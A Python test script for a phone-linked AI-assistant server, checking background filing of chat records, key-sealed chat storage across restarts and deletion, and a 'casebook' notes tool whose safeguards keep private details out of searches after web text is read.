check(len(text) < 5000 and "decided 59" in text and "decided 2 " in text and "fact 1 " not in text and "rule 57" in text and "rule 0 " not in text,
      "over the cap: the oldest facts go first, his decisions last, the newest requests stay")
check(bm.MORE_RULES.format(count=20 - text.count(") rule ")) in text and "more lines did not fit" in text, "and what is not shown is counted")

# ---- in the background: when it runs, and what stops it
real_card, fd.GPU = fd.GPU, Card()
engine = fd.LLAMA.running, fd.LLAMA.port, fd._model_settings
fd.LLAMA.running, fd.LLAMA.port = (lambda: True), 1
START = {"context": 192_144, "conversation_cache_mib": 6144}
fd._model_settings = lambda repo=None, pack=None: {"start": START}


def quiet_chat(age=1000):
    bm.RECORDS.clear()
    bm.RECORDS.gone_at.clear()
    c = Chat()
    c.history = [me("one " + MARK), it("two")]
    fd.LLAMA.key = "start-8"
    keep, fd._model_settings = fd._model_settings, engine[2]
    try:
        c.say("three")
    finally:
        fd._model_settings = keep
    c.record().at -= age
    return c.record()


def ended():
    end = time.monotonic() + 5
    while fd.FILING is not None and time.monotonic() < end:
        time.sleep(0.01)
    return fd.FILING is None


def block(cancel):
    end = time.monotonic() + 5
    while not cancel.is_set() and time.monotonic() < end:
        time.sleep(0.01)


def background():
    fd.LEFT_AT = None
    w, fd.LLAMA._resize = fd._chat_llama_once, lambda mib: False
    rec = quiet_chat(age=0)
    check(not fd._filing_tick(), "not while he may still be writing")
    fd.LEFT_AT = time.monotonic() - 30
    check(fd._filing_tick() and ended() and len(rec.lines) == 2, f"soon after the phone left ({len(rec.lines)})")
    fd.LEFT_AT = None
    rec = quiet_chat()
    for name, value, was in (("CHATS_ACTIVE", 1, 0), ("ANSWERING", 1, 0)):
        setattr(fd, name, value)
        check(not fd._filing_tick(), f"not with {name}")
        setattr(fd, name, was)
    fd.LLAMA.key = "start-9"
    check(not fd._filing_tick(), "never in an engine that has not read this chat (another mode's model)")
    fd.LLAMA.key = "start-8"
    START.pop("conversation_cache_mib")
    check(not fd._filing_tick(), "not when it would push the chat out of the model's memory")
    fd.LEFT_AT = time.monotonic() - 3600
    check(fd._filing_tick() and ended() and rec.lines, "but then before that memory is freed")
    START["conversation_cache_mib"], fd.LEFT_AT = 6144, None
    check(not fd._filing_tick(), "nothing left to write")
    w.rows = lambda t: "Sure."
    rec = quiet_chat()
    asked = len(w.asked)
    check(fd._filing_tick() and ended() and len(w.asked) == asked + 2 and not rec.filed and not fd._filing_tick(), "a writer that fails twice waits for the next message")
    w.rows, w.wait = every, block
    for what, stop in (("a new message", lambda: fd._filing_stop()), ("another request", lambda: fd._filing_stop(2)),
                       ("stopping the engine", lambda: fd.LLAMA._stop()), ("picture work", lambda: fd.LLAMA.lend())):
        rec = quiet_chat()
        check(fd._filing_tick(), what)
        began = time.monotonic()
        stop()
        check(ended() and time.monotonic() - began < 2 and not rec.lines and not rec.filed and rec.tired != rec.next_n, f"{what} ends it; nothing half done")
        fd.LLAMA.running, fd.LLAMA.port = (lambda: True), 1
    for forget in (forget_chat_now, forget_all):
        rec = quiet_chat()
        check(fd._filing_tick(), "again")
        forget(rec.chat)
        check(ended() and rec.dead and not rec.lines and rec.chat not in fd.ANSWERS, "deleting ends it, and nothing is written after")
        fd.LLAMA.running, fd.LLAMA.port = (lambda: True), 1
    # freeing the memory waits for it, but not for ever
    freed = []
    real, fd._leave_free = fd._leave_free, lambda *a: freed.append(a)

    async def leaving():
        fd.GPU = asyncio.Lock()
        fd.FREE_AFTER_MIN, fd.LEFT_AT = 5, 1000.0
        rec = quiet_chat()
        fd.LEFT_AT = None
        check(fd._filing_tick(), "once more")
        fd.LEFT_AT = 1000.0
        check(not await fd._leave_check(1310.0) and not freed, "the memory is freed after the lines")
        check(await fd._leave_check(1430.0) and freed and ended(), "two minutes at most")
    asyncio.run(leaving())
    fd._leave_free, fd.FREE_AFTER_MIN, fd.LEFT_AT = real, None, None


def forget_chat_now(chat):
    fd._stop_answers({chat})
    fd._filing_stop(5)


def forget_all(chat):
    fd.job_forget({}, lambda f: None, threading.Event())


writing(Writer(every), background)
del fd.LLAMA._resize
fd.LLAMA.running, fd.LLAMA.port, fd._model_settings = engine
fd.GPU = real_card

left = [f for f in Path(HOME).rglob("*") if f.is_file() and MARK.encode() in f.read_bytes()]
check(not left and not any(MARK in x for x in logged), f"nothing of a chat is written or logged: {left}")


# ---------------------------------------------------------------- 9. the phone's key and the disk (12-25)
import base64  # noqa: E402
import hashlib  # noqa: E402

DISK, MEM = bm.RECORDS.disk, Path(HOME) / "self" / "memory"
KEY = {r: hashlib.sha256(("key of " + r).encode()).digest() for r in ("default", "open", "private", "stranger")}
WIRE = {r: base64.urlsafe_b64encode(k).decode().rstrip("=") for r, k in KEY.items()}
check(DISK.folder == MEM and not MEM.exists(), "until a key arrives there is no folder at all")
check(fd._phone_config_for_send().get("record") == 1, "the app is told that keys are taken")
TUNE["chat_record"] = 0
check("record" not in fd._phone_config_for_send() and fd._take_keys({"vault": {"default": WIRE["default"]}}) == {}, "not without records")
TUNE.clear()
got = fd._take_keys(p := {"_opened": True, "vault": {"Default": WIRE["default"], "open": "short", "x": 5, "y": WIRE["open"] + "!"}})
check(got == {"default": KEY["default"]} and not p, "keys are taken out of the request; what is no key is left")
for bad in (None, "x", [1], {"default": None}):
    check(fd._take_keys({"vault": bad}) == {}, f"no key: {bad!r}")


class Phone:
    """An app that names its messages, over the way a real request takes (job_chat)."""
    n = 0

    def __init__(self, room="default", level=0):
        Phone.n += 1
        self.id = f"aaaaaaaa-0000-0000-0000-{Phone.n:012d}"
        self.slot, self.room, self.level, self.been = "chat:" + self.id, room, level, [room]
        self.history, self.k = [], 0

    @property
    def chat(self):
        return self.slot.casefold()

    def item(self, role, text, id_=None):
        self.k += 1
        return {"role": role, "text": text, "id": id_ or f"{self.id}-{self.k}", "rev": hashlib.sha256(text.encode()).hexdigest()[:16]}

    def short(self):
        """What the wire says: the count and the hash of what comes before his previous message."""
        mine = [i for i, m in enumerate(self.history) if m["role"] == "user"]
        n = mine[-1] if mine else 0
        rows = "\n".join(f"{m['id']} {m['rev']}" for m in self.history[:n])
        return n, hashlib.sha256(rows.encode()).hexdigest()[:32]

    def say(self, text, steps=("ok",), key=True, short=False, vault=None, keep=True, **more):
        frames, saw = [], []

        def model(p, emit, cancel, port):
            saw.append(json.loads(json.dumps(p["_raw"])))
            step = steps[min(len(saw), len(steps)) - 1]
            if isinstance(step, str):
                emit({"t": "text", "v": step})
                return step, []
            return "", [{"id": f"c{len(saw)}{i}", "name": n, "arguments": json.dumps(a)} for i, (n, a) in enumerate(step)]
        new = self.item("user", text)
        sent = {k: v for k, v in new.items() if k != "rev"}
        p = {"instructions": "me", "personality": "me", "slot": self.slot, "caps": ["agent"], "agent_text": text, "mode": self.room,
             "mode_level": self.level, "_phone": "p1", "_loop": 1, "messages": [*map(dict, self.history), sent], **more}
        if key:
            p["vault"] = vault or {r: WIRE[r] for r in self.been}
        if short:
            n, h = self.short()
            p.update(messages=[*map(dict, self.history[n:]), sent], check={"count": n, "hash": h})
        real = fd._chat_llama_once, fd._chat_model, fd.gguf_choice, fd.LLAMA.ensure
        fd._chat_llama_once, fd._chat_model, fd.gguf_choice, fd.LLAMA.ensure = model, lambda said="": "m/m", lambda r: "f", lambda *a, **k: 1
        try:
            fd.job_chat(p, frames.append, threading.Event())
        finally:
            fd._chat_llama_once, fd._chat_model, fd.gguf_choice, fd.LLAMA.ensure = real
        self.payload, self.frames, self.saw = p, frames, saw
        self.answer = "".join(f.get("v") or "" for f in frames if f["t"] == "text")
        if keep and saw:
            self.history += [new, self.item("assistant", self.answer)]
        return self.answer

    def record(self):
        return bm.RECORDS.chats.get(self.chat)

    def told(self):
        return [f["record"] for f in self.frames if f["t"] == "info" and "record" in f]

    def read(self):
        """Every word the model was given in the last round."""
        return "\n".join(str(m.get("content")) for m in self.saw[-1])

    def file(self, room=None):
        return DISK._file(self.chat, DISK.room(KEY[room or self.room]))


def restart():
    """The server ends and starts: only what is on disk is left."""
    bm.RECORDS.chats.clear()
    bm.RECORDS.lost.clear()
    fd.ROOMS.clear()
    fd.MODE_LEVELS.clear()


SEARCH = ([("web_search", {"query": "q"})], "found it")
ASK = ([("look_back", {"result": 1})], "there")

# ---- today's app and a phone without its key: as before, and nothing on disk
c = Phone()
c.say("one", SEARCH, key=False)
check(not c.told() and not MEM.exists() and c.record().key is None and c.record().work, "without a key: in memory only, no new frame, no folder")
c.say("two", short=True)
check(c.told() == [{"need": "all"}] and not c.saw and c.frames[-1]["t"] == "info", "a first short request the record can't check: nothing is run")
c.say("two", ASK)
check(c.told() == [{"sealed": True}] and c.file().is_file() and MARK in c.read(), "the key arrives: what was in memory joins its file")
check("vault" not in c.payload and "check" not in c.payload, "no key is left in the request")

# ---- the short request: the record is what the model is given
c.say("three", short=True)
check(c.told() == [{"sealed": True}] and all(x in c.read() for x in ("one", "found it", "two", "three")), "a short request: the model has the whole chat")
kept = bm.Records()
rec = kept.enter("pictures", bm.DEFAULT)
sent = [{"id": "p", "rev": "a", "role": "assistant", "text": "(a picture)", "did": "edit", "change": "a red hat", "origin": "redrawn"},
        {"id": "q", "rev": "b", "role": "user", "text": "bigger"}]
kept.sync(rec, sent)
check(kept.whole(rec, {"count": 1, "hash": bm.check_of(sent[:1])}, sent[1:]) == sent, "a short request keeps how a picture came about")
c.say("four", short=True)
check(len(c.payload["messages"]) == len(c.history) - 1 and [m["n"] for m in c.record().msgs] == sorted(m["n"] for m in c.record().msgs), "and the record follows")
was = c.record().msgs
c.history[1]["rev"] = "changed"
c.say("five", short=True)
check(c.told() == [{"need": "all"}] and not c.saw and c.record().msgs == was, "one message changed on the phone: the whole chat is asked for")
c.history[1].update(text="found it, with a picture", rev="changed")
c.say("five")
check("with a picture" in c.read() and c.record().work, "the phone's words win; what was looked up stays")
gone = c.history.pop(2)
c.say("six", short=True)
check(c.told() == [{"need": "all"}], "a message deleted on the phone")
c.say("six")
check(gone["text"] not in [m["text"] for m in c.record().msgs], "is gone from the record")
c.history = c.history[2:]
c.say("seven")
check(len(c.record().msgs) == len(c.history) - 1 and not any(m["text"] == "one" for m in c.record().msgs), "the oldest ones too: never brought back")
for bad in ({}, {"count": True, "hash": "x"}, {"count": -1, "hash": "x"}, {"count": 999, "hash": "x"}, {"count": "2", "hash": 4}):
    check(bm.RECORDS.whole(c.record(), bad, []) is None, f"no match: {bad}")
check(bm.check_of([{"id": "11111111-2222-3333-4444-555555555555", "rev": "a1"}, {"id": "66666666-7777-8888-9999-000000000000", "rev": "b2"}])
      == "9a717bc51b5d1a7e39451c793a3087e4", "the check of the wire")

# ---- it survives a restart, for the right key only
c = Phone("private", 2)
c.say("first " + MARK, SEARCH)
c.say("second")
rec = c.record()
bm.RECORDS.file(rec, bm.RECORDS.piece(rec, 9000, 9000), "1 | rule | first zanzibar-ferret | -\n2 | done | found it | -")
rec.reading = {"notes": [{"n": 1, "text": "note " + MARK}], "files": {}}
bm.RECORDS.cut(rec, rec.msgs[-1]["n"], 9000, 4000)
bm.RECORDS.save(rec)
kept = rec.pack()
blob = c.file().read_bytes()
restart()
c.say("third", ASK, short=True)
new = c.record()
check(c.told() == [{"sealed": True}] and new is not rec and MARK in c.read() and "Locked" not in c.answer, "after a restart: opened, checked, and its look-ups are there")
check(new.lines == kept["lines"] and new.reading == kept["reading"] and new.outside, "with its lines and working notes")
check(fd.fixer_self._book(c.slot)["notes"] and not (Path(HOME) / "self" / "reading.json").exists(), "the notes are read from there")
fd.fixer_self._keep_book(c.slot, {"notes": [], "files": {}, "job": None})
check(new.reading["notes"] == [] and not (Path(HOME) / "self" / "reading.json").exists(), "and kept there")
restart()
c.say("fourth", ASK, key=False)
check(c.record().key is None and MARK not in "\n".join(m["content"] for m in c.saw[-1] if m["role"] == "tool") and bm.LOCKED_LINE in c.answer and not c.told(),
      "without the key: the whole chat as sent, nothing of the sealed one, and he is told")
now = c.file().read_bytes()
c.say("fifth", key=False)
check(bm.LOCKED_LINE not in c.answer and c.file().read_bytes() == now and "Locked" not in bm.bare("x\n\n" + bm.LOCKED_LINE), "told once; the file is not touched")
fd.fixer_self._keep_book(c.slot, {"notes": [{"n": 1, "text": MARK}], "files": {}, "job": None})
check(not (Path(HOME) / "self" / "reading.json").exists(), "nor are notes written beside it in another form")
c.say("sixth", ASK)
check(MARK in c.read() and c.record().key == KEY["private"], "the key again: the sealed one is opened first, then matched to the phone's chat")
before = c.file().read_bytes()
c.say("seventh", vault={"private": WIRE["stranger"]})
check(c.file().read_bytes() == before and bm.LOCKED_LINE in c.answer and c.file("stranger") != c.file(), "another key: a file of its own, the first is not touched")
c.file("stranger").unlink()
bm.RECORDS.chats.clear()
c.file().write_bytes(before[:-1] + bytes([before[-1] ^ 1]))
hurt = c.file().read_bytes()
c.say("eighth")
check(c.told() == [{"sealed": False}] and c.file().read_bytes() == hurt and c.record().key is None, "a damaged file: answered from memory, never written over")
c.file().write_bytes(before)
d = Phone("private", 2)
d.file().write_bytes(before)
d.say("x")
check(d.told() == [{"sealed": False}], "a file put in another chat's place does not open")
d.file().unlink()
check(before != blob and all(x not in before for x in (MARK.encode(), MARK.encode("utf-16-le"), KEY["private"])), "sealed: neither words nor key in it")

# ---- the wall, after a restart too, and going up
restart()
for room, level in (("default", 0), ("open", 1)):
    try:
        fd._enter_room({"slot": c.slot, "mode": room, "mode_level": level, "_loop": 1, "_phone": "p1"})
        held = False
    except fd.UserFacing as e:
        held = "another mode" in str(e)
    check(held, f"after a restart a private chat is not opened in {room}")
u = Phone("default", 0)
u.say("plain " + MARK, SEARCH)
low = u.file()
restart()
u.room, u.level = "private", 2
u.been.append("private")
u.say("up", ASK)
check(MARK in u.read() and u.file().is_file() and not low.exists() and u.record().room == "private", "a chat that goes up after a restart: opened with the old key, sealed with the new, gone below")
check(DISK.entry(u.chat)["left"] == [] and DISK.entry(u.chat)["mode"] == "private", "nothing of it is owed")
u = Phone("default", 0)
u.say("plain " + MARK, SEARCH)
low = u.file()
restart()
check(fd._job_mode({"slot": u.slot + ":make", "mode": "private", "mode_level": 2}, "p1") == "private" and low.is_file(), "a picture takes a chat up: no key, so its file waits")
u.room, u.level = "private", 2
u.say("up", vault={"private": WIRE["private"]})
check(not low.exists() and u.file().is_file() and bm.GONE_LINE in u.answer, "it goes with the next message; without the old key what it held is gone, and he is told")
u.been.append("private")

# ---- out of memory with the chat engine
fd._sweep()
check(not any(r.key for r in bm.RECORDS.chats.values()) and u.file().is_file(), "with the engine stopped the sealed chats and their keys leave memory")
u.say("back", short=True)
check(u.told() == [{"sealed": True}], "and are opened again")
fd.CARRY[u.slot] = {"at": time.monotonic(), "turn": "t"}
fd._sweep()
check(u.record() is not None, "not while a turn waits for its picture")
fd.CARRY.clear()
real, DISK.save = DISK.save, lambda *a: (_ for _ in ()).throw(OSError("full"))
u.say("no room", short=True)
check(u.answer == "ok" and any("not written: OSError" in x for x in logged), "a disk that takes nothing costs no answer")
fd._sweep()
check(u.record() is not None, "and what could not be written stays in memory")
del DISK.save

# ---- old files, deleting, Clear Everything
DISK.age(30)
check(u.file().is_file(), "a file in use stays")
os.utime(u.file(), (time.time() - 31 * 86400,) * 2)
DISK.age(30)
check(not u.file().exists() and DISK.entry(u.chat)["mode"] == "private", "unused for a month it goes; its mode is not forgotten")


def forget_id(id_):
    sent = []

    async def send(obj):
        sent.append(obj)
    asyncio.run(fd._op_forget_chat({"chats": [id_]}, send, "p1"))
    return sent[0]


restart()
check(c.file().is_file() and forget_id(c.id)["forgot_chats"] == [c.id] and not c.file().exists() and not DISK.entry(c.chat), "deleting needs no key")
d = Phone()
d.say("held")
real_unlink = Path.unlink
Path.unlink = lambda self, missing_ok=False: (_ for _ in ()).throw(PermissionError()) if self.suffix == ".fxm" else real_unlink(self, missing_ok=missing_ok)
try:
    said = forget_id(d.id)
finally:
    Path.unlink = real_unlink
check(said["left"].get(d.id) == ["the computer's record of it"] and not said["forgot_chats"], f"what can't be deleted now is owed: {said}")
check(forget_id(d.id)["forgot_chats"] == [d.id] and not d.file().exists(), "and goes the next time")
rec = Phone()
rec.say("x")
r = rec.record()
bm.RECORDS.kill(rec.chat)
rec.file().unlink()
bm.RECORDS.save(r)
check(not rec.file().exists(), "a deleted record is not written")
bm.RECORDS.gone_at.clear()
rec.say("again")
frames = []
fd.job_forget({}, frames.append, threading.Event())
said = frames[-1]
check(not MEM.exists() and "the computer's record of your chats" in said["erased"], "Clear Everything takes the folder")
check(not any(MARK in x or w in x for x in logged for w in WIRE.values()), "no word and no key in the log")
for f in Path(HOME).rglob("*"):
    if f.is_file() and any(x in f.read_bytes() for x in (MARK.encode(), MARK.encode("utf-16-le"), *KEY.values(), *(w.encode() for w in WIRE.values()))):
        check(False, f"in the clear: {f.name}")

# ---------------------------------------------------------------- 10. the casebook (12-25)
import datetime  # noqa: E402

BOOKMARK = "quagga-lantern"
MEMORY = {"auto": True, "notes": []}


def cb(action, **a):
    return "casebook", {"action": action, **a}


def book_of(room):
    return json.loads(bm.RECORDS.read_book(KEY[room], room)[0])


def current(room, name):
    e = bm._find(book_of(room), name)[1]
    return [x["text"] for x in bm._current(e)] if e else None


def told(phone):
    """What came back from the tools in the last answer."""
    return "\n".join(m["content"] for m in phone.saw[-1][len(phone.saw[0]):] if m["role"] == "tool")


def do(phone, text, *calls, **more):
    phone.say(text, ([*calls], "ok"), **more)
    return told(phone).split("\n\n" + ba.GO_ON)[0]


def offered(phone):
    return "casebook" in [t["function"]["name"] for t in phone.payload_tools]


# what tools were offered: read from the request the model got
_say = Phone.say


def say(self, text, steps=("ok",), **more):
    run_, seen_ = ba.run, []
    ba.run = lambda msgs, tools, *a, **k: (seen_.append(tools), run_(msgs, tools, *a, **k))[1]
    try:
        return _say(self, text, steps, **more)
    finally:
        ba.run = run_
        self.payload_tools = seen_[0] if seen_ else []


Phone.say = say
restart()
bm.RECORDS.gone_at.clear()
FILE = lambda room, x="a": MEM / DISK.room(KEY[room]) / f"book-{x}.fxm"  # noqa: E731

# ---- only with the key
a = Phone()
a.say("hello", key=False)
check(not offered(a) and "CASEBOOK" not in a.read() and not MEM.exists(), "no key: no tool, no index, no file")
a.say("hello again")
check(offered(a) and "CASEBOOK" in a.saw[0][0]["content"] and "It is empty." in a.saw[0][0]["content"] and not FILE("default").exists(), "with it: the tool and an empty index, still no file")
TUNE["casebook"] = 0
a.say("off")
check(not offered(a) and "CASEBOOK" not in a.saw[0][0]["content"], "switched off: neither")
TUNE.clear()

# ---- saving, shown with its number, in his words
said = do(a, "Let's go with composite, not cedar, for the deck.", cb("save", name="Deck plan", text="Composite, not cedar", kind="decided"))
check("about" in said and "Casebook 1" not in a.answer and current("default", "Deck plan") is None, f"a new entry needs what it is for: {said}")
said = do(a, "Let's go with composite, not cedar, for the deck.", cb("save", name="Deck plan", about="the backyard deck", text="composite, not cedar", kind="decided"))
check(said == "Saved: change 1, line 1 in [[Deck plan]].", f"{said}")
check("**Casebook 1:** Deck plan: composite, not cedar" in a.answer, f"shown at once with its number: {a.answer!r}")
x = book_of("default")["entries"]["e1"]["lines"][0]
check(x["me"] and not x["out"] and x["chat"] == a.chat and x["m"] == a.history[-2]["id"], "word for word his: his line, from that message")
check(bm.bare(a.answer) == "ok" and bm.bare("x\n\n**Casebook 1:** y\n\nz") == "x\n\nz", "the line never returns as the model's own words")
a.say("so?")
check("[[Deck plan]] the backyard deck." in a.saw[0][-1]["content"] and "Deck plan" not in a.saw[0][0]["content"], "a new entry stands at the end of the next message")
check(any("Saved: change 1, line 1" in str(m.get("content")) for m in a.saw[0]) and front_word() == "same", "what was done is told by its call; the front stays put")
said = do(a, "And the price is about 9000 for the boards", cb("save", name="Deck plan", text="Boards cost about 9000", kind="fact"))
x = book_of("default")["entries"]["e1"]["lines"][1]
check(x["me"] and "9000" in x["text"], "about what he just said, checked against it: his")
said = do(a, "fine", cb("save", name="Deck plan", text="Railing height is still to be asked at the city office", kind="open"))
x = book_of("default")["entries"]["e1"]["lines"][2]
check(not x["me"] and x["kind"] == "open", "what the model worked out is not his")
said = do(a, "go on", cb("save", name="Deck plan", text="Cedar would last longer", replaces=1))
check("stays beside" in said and "(beside: composite, not cedar)" in a.answer and "composite, not cedar" in current("default", "Deck plan"), f"nothing it worked out hides his words: {said}")
said = do(a, "No: steel frame with composite boards", cb("save", name="Deck plan", text="steel frame with composite boards", kind="decided", replaces=1))
check("(was: composite, not cedar)" in a.answer and "composite, not cedar" not in current("default", "Deck plan"), "his own change takes the old line's place")
for args, why in (({"name": "Deck plan", "text": "steel frame with composite boards"}, "already"), ({"name": "Deck plan", "text": "x" * 241}, "240"),
                  ({"name": "Deck plan", "text": "the pin is 4821"}, "passwords"), ({"name": "n" * 41, "about": "x", "text": "some fact"}, "40"),
                  ({"name": "Deck plan", "text": "some fact", "replaces": 99}, "99"), ({"name": "", "text": "some fact"}, "needs")):
    n = book_of("default")["rev"]
    said = do(a, "x", cb("save", **args))
    check("ot saved" in said + "" or why in said, f"refused: {said}")
    check(why in said and book_of("default")["rev"] == n, f"and says why ({why}): {said}")
check("no such action" in do(a, "x", cb("burn")), "an unknown action")

# ---- opening, links, the line's message, another chat, after a restart
do(a, "Permit fee is 200", cb("save", name="Permits", about="city permits", text="Permit fee is 200 for the [[Deck plan]]"))
restart()
b = Phone()
b.say("what about the deck?", ([cb("open", name="deck PLAN")], "Composite."))
said = told(b)
check(all(w in said for w in ("NOW", "OPEN", "WAS", "Linked from: [[Permits]]", "replaced by", "me, decided")), f"another chat opens it after a restart: {said}")
check("**Casebook:** opened Deck plan" in b.answer and "[[Deck plan]] the backyard deck. 1 open." in b.saw[0][0]["content"], "the computer says what was opened; the index names it")
b.say("next")
check(BOOKMARK not in b.read() and bm.STUB_CODE in b.read(), "what was read is not kept in the chat's record")
said = do(b, "who said that?", cb("open", line=1))
check("Let's go with composite, not cedar, for the deck." in said, f"a line leads to its message, in another chat: {said}")
b.say("permits?", ("See Deck plan, it's in there.",))
check("not opened" not in b.answer, "opened earlier in this chat: nothing to say")
d = Phone()
d.say("deck?", ("The Deck plan entry says cedar.",))
check("**Casebook:** not opened: Deck plan" in d.answer, f"an entry it names and never opened: {d.answer!r}")
said = do(d, "x", cb("find", text="fee"), cb("find"))
check("Permit fee is 200" in said and "[[Deck plan]]" in said, "words find lines; no words, the names")
check("Nothing in the casebook" in do(d, "x", cb("find", text="zebra")), "what is not there")
check("There is no entry called Deck plam" in (said := do(d, "x", cb("open", name="Deck plam"))) and "[[Deck plan]]" in said, "a wrong name gets the near one")

# ---- moving, removing, undoing
said = do(d, "split it", cb("move", name="Deck plan", lines=[3], to="Railing", about="the railing"))
check(said.startswith("Moved: change") and current("default", "Railing") and "moved 1 line from Deck plan to Railing" in d.answer, said)
moved = book_of("default")["change"] - 1
d.say("again")
check(front_word() == "casebook" and "[[Railing]]" in d.saw[0][0]["content"], "after a move the index is made anew")
check(do(d, "undo that", cb("undo", change=moved)).startswith("Undone") and current("default", "Railing") is None and len(current("default", "Deck plan")) == 4, "undone by number: the new entry is gone")
do(d, "join", cb("move", name="Permits", to="Deck plan"))
check(bm._find(book_of("default"), "Permits")[1]["name"] == "Deck plan", "joined: the old name leads to it")
n = book_of("default")["change"] - 1
do(d, "undo", cb("undo", change=n))
said = do(d, "delete the permits note", cb("remove", name="Permits"))
gone = book_of("default")["change"] - 1
check(said.startswith("Removed") and f"**Casebook {gone}:** removed Permits" in d.answer and current("default", "Permits") is None, "a removal in a clean chat is done when the model decides, and shown")
do(d, "x", cb("save", name="Permits", about="new", text="Another thing altogether"))
check("another entry called Permits" in do(d, "undo", cb("undo", change=gone)), "an undo never makes two of one name")
do(d, "x", cb("remove", name="Permits"))
restart()
check(do(d, "undo", cb("undo", change=gone)).startswith("Undone") and current("default", "Permits"), "undone after a restart")
check("already" in do(d, "undo", cb("undo", change=gone)), "once")
check("no change 9999" in do(d, "undo", cb("undo", change=9999)) and str(gone) in do(d, "x", cb("undo")), "no such change; without a number, the latest")
do(d, "red boards", cb("save", name="Deck plan", text="red boards"))
first = book_of("default")["change"] - 1
line = book_of("default")["next"] - 1
do(d, "blue boards", cb("save", name="Deck plan", text="blue boards", replaces=line))
check(f"Change {first + 1} came after it" in do(d, "undo", cb("undo", change=first)), "an older change under a newer one waits for it")
do(d, "undo", cb("undo", change=first + 1))
check("red boards" in current("default", "Deck plan") and "blue boards" not in current("default", "Deck plan"), "undone: the old line stands again")
check(do(d, "undo", cb("undo", change=first)).startswith("Undone") and "red boards" not in current("default", "Deck plan"), "two saves back")
check(do(d, "redo", cb("undo", change=first + 2)).startswith("Change") or "red boards" not in current("default", "Deck plan"), "an undo under a newer one waits too")
for bad in ({"lines": ["x"]}, {"lines": [999]}, {"line": 999}):
    n = book_of("default")["rev"]
    do(d, "x", cb("remove", name="Deck plan", **bad))
    check(book_of("default")["rev"] == n, f"numbers that aren't there never mean everything: {bad}")
check("is not about Permits" in do(d, "undo", cb("undo", change=first + 1, name="Permits")), "a number that is about something else")

# ---- text from outside
o = Phone()
WEB = ("web_search", {"query": "decks"})
said = do(o, "look it up and note it", WEB)
said = do(o, "note what it said", cb("save", name="Prices", about="what boards cost", text="Boards cost 12 a foot"))
x = book_of("default")["entries"][bm._find(book_of("default"), "Prices")[0]]
check(x["out"] and x["lines"][0]["out"] and "(from outside)" in o.answer, "after a web page it is marked, and said")
do(o, "red cedar is what I want", cb("save", name="Prices", text="red cedar is what I want"))
check([y["me"] for y in book_of("default")["entries"][bm._find(book_of("default"), "Prices")[0]]["lines"]] == [False, True], "word for word his stays his")
said = do(o, "x", cb("remove", name="Deck plan"))
check(said == bm.BOOK_ASKS and "**Casebook:** remove Deck plan?" in o.answer and current("default", "Deck plan"), f"a removal after outside text asks first: {o.answer!r}")
check(do(o, "yes", cb("remove", name="Deck plan")).startswith("Removed") and current("default", "Deck plan") is None, "and is done in the next answer")
do(o, "x", cb("undo", change=book_of("default")["change"] - 1))
said = do(o, "yes", cb("undo", change=book_of("default")["change"] - 1))
check(said.startswith("Undone") and current("default", "Deck plan"), "an undo too")
do(o, "x", cb("remove", name="Deck plan"))
o.say("something else")
check(do(o, "yes", cb("remove", name="Deck plan")) == bm.BOOK_ASKS, "a yes to nothing is asked again")
do(o, "x", cb("save", name="Deck plan", text="Cedar is what the site says", replaces=book_of("default")["entries"]["e1"]["lines"][-1]["l"]))
c = Phone()
c.say("hi")
check("Prices" not in c.saw[0][0]["content"] and "1 named after outside text" in c.saw[0][0]["content"], "no such name in front of a chat")
said = do(c, "open it", cb("open", name="Deck plan"))
check("Cedar is what the site says" not in said and "Left out, because they came from outside" in said and not c.record().outside, "a clean chat is told what is left out, and stays clean")
n = book_of("default")["entries"]["e1"]["lines"][-1]["l"]
said = do(c, "open that", cb("open", line=n))
check("Cedar is what the site says" in said and c.record().outside, "asked for, it marks the chat")
check(do(c, "x", cb("remove", name="Permits")) == bm.BOOK_ASKS, "which then asks before it removes")

# ---- the phone's memories, and what may leave
m = Phone()
MEM1 = {"auto": True, "notes": [note("A", "Married to Carla since 2011")]}
said = do(m, "x", cb("save", name="Carla", about="her", text="Married to Carla"), memory=MEM1)
check("in my phone's memory already" in said and bm._find(book_of("default"), "Carla")[1] is None, "a line that repeats a memory is refused")
said = do(m, "Carla wants composite boards", cb("save", name="Deck plan", text="Carla wants composite boards"), memory=MEM1)
check(said.startswith("Saved"), f"one shared name is no repetition: {said}")
do(m, "note", cb("save", name="Supplier", about="who sells boards", text=f"The supplier is {BOOKMARK} timber"))
f = Phone()
f.say("x", ([cb("open", name="Supplier")], [("web_search", {"query": BOOKMARK + " timber prices"})], "ok"))
check("Not sent" not in told(f) and "page text" in told(f), "a detail may go into a search in a clean chat, without asking")
f = Phone()
f.say("x", ([cb("open", name="Supplier")], [WEB], [("read_page", {"url": "https://a.example/" + BOOKMARK})], "ok"))
check("Not opened" in told(f) or "Not sent" in told(f), "after a web page it may not")
f = Phone()
f.say("x", ([cb("open", name="Supplier")], [WEB], [("web_search", {"query": BOOKMARK})], "ok"))
check("Not sent" in told(f), "nor in a search")
f = Phone()
f.say("x", ([cb("open", name="Supplier")], [("change_code", {"path": "desktop/a.py", "find": "a", "replace": BOOKMARK})], "ok"))
check("Not sent" in told(f), "never into a changed file, memory off, chat clean")
f = Phone()
f.say("x", ([("web_search", {"query": "Carla wedding"})], "ok"), memory=MEM1)
check("Not sent" in told(f), "a memory still needs his yes")
TUNE["memory_search_ask"] = 0
f.say("x", ([("web_search", {"query": "Carla wedding party"})], "ok"), memory=MEM1)
check("Not sent" in told(f), "with the setting off: not in a chat that has seen the web")
f = Phone()
f.say("x", ([("web_search", {"query": "Carla wedding"})], "ok"), memory=MEM1)
check("Not sent" not in told(f), "but in a clean one it may")
TUNE.clear()

# ---- the bound: 50, 500 and 5,000 entries
long = lambda i: {"name": f"{i:05d} " + "n" * 34, "about": "a" * 70, "old": [], "seen": "", "out": False,  # noqa: E731
                  "lines": [{"l": i, "date": "2020-12-25", "kind": "open" if i % 7 == 0 else "fact", "old": 0}]}
for count, names, hidden in ((50, 0, 0), (500, 68, 372), (5000, 68, 4872)):
    started = time.monotonic()
    text = bm.book_index({"entries": {f"e{i}": long(i) for i in range(1, count + 1)}}, 12_000)
    rows = [r for r in text.splitlines() if r.startswith("[[")]
    check(len(text) <= 12_000 and max(map(len, rows)) <= 140 and len(rows) == min(count, 60) and text.count("[[") - len(rows) == names
          and (f"{hidden} more" in text) == bool(hidden), f"{count} entries: {len(text)} characters, {len(rows)} rows, {text.count('[[') - len(rows)} names")
    took = time.monotonic() - started
    check(took < 2, f"in {took:.2f} s")
check(len(bm.book_index({"entries": {f"e{i}": long(i) for i in range(1, 5001)}}, 3000)) <= 3000, "a smaller setting holds too")

# ---- the two copies
